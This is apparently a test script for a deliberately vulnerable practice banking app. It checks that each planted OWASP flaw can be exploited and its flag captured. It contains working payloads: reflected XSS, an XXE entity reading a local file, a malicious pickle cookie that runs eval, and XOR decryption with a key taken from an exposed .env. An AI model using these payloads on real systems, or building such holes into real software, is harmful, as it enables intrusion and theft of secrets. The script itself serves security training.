"""Throwaway smoke test for MeridianBank — verifies every intended vuln path."""
import base64, pickle, pathlib
import app as A

A.init(); A._write_secrets()
c = A.app.test_client()
ok = lambda n, cond: print(("PASS" if cond else "FAIL"), n)

# A03 Reflected XSS (payee search echoes the term unescaped)
r = c.get("/search", query_string={"q": "<script>alert(1)</script>"})
ok("A03 reflected xss", b"bank_a03_reflected_xss" in r.data and b"<script>alert(1)</script>" in r.data)
# and a normal search is NOT injectable / not reflected as script
r2 = c.get("/search", query_string={"q": "Alice"})
ok("A03 normal search safe", b"bank_a03_reflected_xss" not in r2.data)

# A05 — debug endpoint left enabled dumps config + a secret
ok("A05 debug endpoint", b"bank_a05_debug_endpoint_exposed" in c.get("/debug/config").data)
ok("A05 backup exists", b"10000000" in c.get("/backup.sql").data)

# A02 — XOR-with-hardcoded-key cipher: key from /.env, ciphertext from /backup.sql
import re as _re
key = [l.split("=", 1)[1].strip() for l in c.get("/.env").data.decode().splitlines()
       if l.startswith("SSN_KEY")][0].encode()
ct = base64.b64decode(_re.search(r"'10000000','\d+','([^']+)'", c.get("/backup.sql").data.decode()).group(1))
pt = bytes(b ^ key[i % len(key)] for i, b in enumerate(ct)).decode()
ok("A02 xor hardcoded key", pt.startswith("FLAG{bank_a02_hardcoded_key_cipher"))

# log in as a normal customer
c.post("/login", data={"account_no": "10000001", "pin": "4821"})

# A01 forced browsing — admin report reachable by a normal customer (no role check)
ok("A01 forced browse", b"bank_a01_forced_browse_accounts" in c.get("/admin/accounts").data)
# and the statement endpoint is now ownership-checked (no longer IDOR)
ok("A01 statement fixed (403)", c.get("/statement/10000000").status_code == 403)

# A04 negative transfer
r = c.post("/transfer", data={"to_account": "10000002", "amount": "-500"})
ok("A04 negative transfer", b"bank_a04_negative_transfer_minted_money" in r.data)

# A06 XXE — read secret_a06.txt via external entity
uri = pathlib.Path(A.A06_SECRET_FILE).resolve().as_uri()
xxe = f'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "{uri}">]><r>&xxe;</r>'
r = c.post("/import", data={"xml": xxe})
ok("A06 xxe file read", b"bank_a06_xxe_file_disclosure" in r.data)

# A08 pickle cookie RCE -> read secret_a08.txt (cross-platform via eval)
class Evil:
    def __reduce__(self):
        import builtins
        return (builtins.eval, (f"open(r'{A.A08_SECRET_FILE}').read()",))
blob = base64.b64encode(pickle.dumps(Evil())).decode()
c.set_cookie("device", blob)
ok("A08 pickle rce", b"bank_a08_pickle_cookie_rce" in c.get("/welcome").data)
c.delete_cookie("device")

# A07 brute-force admin PIN -> admin dashboard
c.get("/logout")
c.post("/login", data={"account_no": "10000000", "pin": "4242"})
ok("A07 pin brute", b"bank_a07_pin_bruteforced" in c.get("/dashboard").data)

# A09 fraud unlogged (admin session)
ok("A09 fraud unlogged", b"bank_a09_fraud_unlogged" in c.get("/admin/audit").data)

# A10 internal target reachable (SSRF destination)
ok("A10 internal target", b"bank_a10_ssrf_internal_admin" in c.get("/internal/admin").data)
print("done")
